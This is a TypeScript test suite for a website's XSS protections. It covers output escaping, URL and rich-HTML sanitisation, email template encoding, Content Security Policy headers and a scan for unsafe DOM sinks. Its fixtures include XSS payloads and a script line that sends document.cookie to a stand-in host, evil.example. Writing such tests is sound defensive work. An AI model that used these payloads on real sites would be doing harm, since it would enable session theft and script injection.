import { describe, it } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import {
  API_CSP_DIRECTIVES,
  PAGE_CSP_DIRECTIVES,
  applySecurityHeaders,
} from "../lib/access-control";
import { buildCustomerConfirmationEmail } from "../lib/mailer";
import {
  encodeMailtoHref,
  encodeTelHref,
  escapeHtmlText,
  safeJsonForScript,
  sanitizeHref,
  sanitizeRichHtml,
} from "../lib/xss";

const ROOT = process.cwd();

function collectTsxFiles(dir: string): string[] {
  const full = path.join(ROOT, dir);
  if (!fs.existsSync(full)) return [];
  const out: string[] = [];
  for (const entry of fs.readdirSync(full, { withFileTypes: true })) {
    const rel = path.join(dir, entry.name);
    if (entry.isDirectory()) {
      out.push(...collectTsxFiles(rel));
    } else if (/\.(ts|tsx)$/i.test(entry.name)) {
      out.push(rel);
    }
  }
  return out;
}

describe("Context-aware XSS output encoding & HTML sanitization", () => {
  it("escapes HTML special characters in text and attribute contexts", () => {
    const payload = `<img src=x onerror="alert('xss')" />`;
    const escaped = escapeHtmlText(payload);
    assert.equal(escaped.includes("<"), false);
    assert.equal(escaped.includes(">"), false);
    assert.equal(escaped.includes('"'), false);
    assert.equal(escaped.includes("'"), false);
    assert.ok(escaped.includes("&lt;img"));
  });

  it("escapes </script>, >, &, and line separators in JSON-LD script payloads", () => {
    const malicious = {
      name: `Test</script><script>alert(1)</script>&\u2028\u2029`,
    };
    const serialized = safeJsonForScript(malicious);
    assert.equal(serialized.includes("</script>"), false);
    assert.equal(serialized.includes("<"), false);
    assert.equal(serialized.includes(">"), false);
    assert.equal(serialized.includes("&"), false);
    assert.ok(serialized.includes("\\u003c/script\\u003e"));
  });

  it("blocks javascript:, vbscript:, data:, and obfuscated control-char URLs in sanitizeHref", () => {
    for (const badUrl of [
      "javascript:alert(1)",
      "  JaVaScRiPt:alert(1)",
      "java\nscript:alert(1)",
      "data:text/html,<script>alert(1)</script>",
      "vbscript:msgbox(1)",
      "//evil.example/phish",
    ]) {
      assert.equal(sanitizeHref(badUrl), "#");
    }

    assert.equal(sanitizeHref("https://powerdigitizing.com/quote"), "https://powerdigitizing.com/quote");
    assert.equal(sanitizeHref("/collections/pvc-patches"), "/collections/pvc-patches");
    assert.equal(encodeMailtoHref("design@powerdigitizing.com"), "mailto:design@powerdigitizing.com");
    assert.equal(encodeMailtoHref('evil" onclick="alert(1)'), "#");
    assert.equal(encodeTelHref("+1 (316) 444-1366"), "tel:+13164441366");
  });

  it("sanitizes stored/reflected rich HTML by stripping scripts, event handlers, SVGs, and unsafe hrefs", () => {
    const dirty = `
      <p onclick="alert(1)">Hello <strong>Customer</strong></p>
      <script>fetch('https://evil.example?c='+document.cookie)</script>
      <svg onload="alert(2)"><circle /></svg>
      <img src="x" onerror="alert(3)" />
      <a href="javascript:alert(4)" onmouseover="alert(5)">Click me</a>
      <a href="https://powerdigitizing.com/quote" style="background:url(javascript:alert(6))">Safe Link</a>
    `;

    const clean = sanitizeRichHtml(dirty);
    assert.equal(/<script/i.test(clean), false);
    assert.equal(/<svg/i.test(clean), false);
    assert.equal(/<img/i.test(clean), false);
    assert.equal(/\bon\w+\s*=/i.test(clean), false);
    assert.equal(/javascript:/i.test(clean), false);
    assert.equal(/\bstyle\s*=/i.test(clean), false);
    assert.ok(clean.includes("<p>Hello <strong>Customer</strong></p>"));
    assert.ok(clean.includes('<a href="https:&#x2F;&#x2F;powerdigitizing.com&#x2F;quote" rel="noopener noreferrer">Safe Link</a>'));
  });

  it("encodes untrusted customer input and URLs inside dynamic confirmation email templates", () => {
    const email = buildCustomerConfirmationEmail({
      kind: "contact",
      customerName: `<script>alert("xss")</script>`,
      customerEmail: "user@example.com",
      summaryRows: [{ label: "Company", value: `<img src=x onerror=alert(1)>` }],
      messageLabel: "Message",
      messageBody: `"><svg onload=alert(1)>`,
      siteUrl: "javascript:alert(1)",
    });

    assert.equal(email.html.includes("<script>"), false);
    assert.equal(email.html.includes("<img"), false);
    assert.equal(email.html.includes("<svg"), false);
    assert.equal(email.html.includes("javascript:alert"), false);
  });
});

describe("Content Security Policy & DOM XSS static guardrails", () => {
  it("applies restrictive CSP to HTML pages and default-src 'none' CSP to API JSON responses", () => {
    const htmlRes = applySecurityHeaders(
      new Response("<html></html>", {
        headers: { "content-type": "text/html; charset=utf-8" },
      }),
      { isApi: false }
    );
    const pageCsp = htmlRes.headers.get("content-security-policy") ?? "";
    assert.equal(pageCsp, PAGE_CSP_DIRECTIVES);
    assert.ok(pageCsp.includes("object-src 'none'"));
    assert.ok(pageCsp.includes("frame-ancestors 'none'"));
    assert.ok(pageCsp.includes("base-uri 'self'"));
    assert.ok(pageCsp.includes("form-action 'self'"));
    assert.equal(htmlRes.headers.get("x-frame-options"), "DENY");
    assert.equal(htmlRes.headers.get("x-content-type-options"), "nosniff");

    const apiRes = applySecurityHeaders(
      new Response('{"ok":true}', {
        headers: { "content-type": "application/json; charset=utf-8" },
      })
    );
    assert.equal(apiRes.headers.get("content-security-policy"), API_CSP_DIRECTIVES);
    assert.ok(API_CSP_DIRECTIVES.includes("default-src 'none'"));
  });

  it("contains no raw JSON.stringify in dangerouslySetInnerHTML or unsafe DOM sinks in app/ and components/", () => {
    const files = [...collectTsxFiles("app"), ...collectTsxFiles("components")];
    for (const relPath of files) {
      const content = fs.readFileSync(path.join(ROOT, relPath), "utf8");
      assert.equal(
        /dangerouslySetInnerHTML=\{\{\s*__html:\s*JSON\.stringify/.test(content),
        false,
        `Use jsonLdString() instead of raw JSON.stringify in ${relPath}`
      );
      assert.equal(
        /\.(innerHTML|outerHTML|insertAdjacentHTML)\s*=|\bdocument\.write(ln)?\s*\(|\beval\s*\(|\bnew Function\s*\(/.test(
          content
        ),
        false,
        `Unsafe DOM sink found in ${relPath}`
      );
    }
  });
});
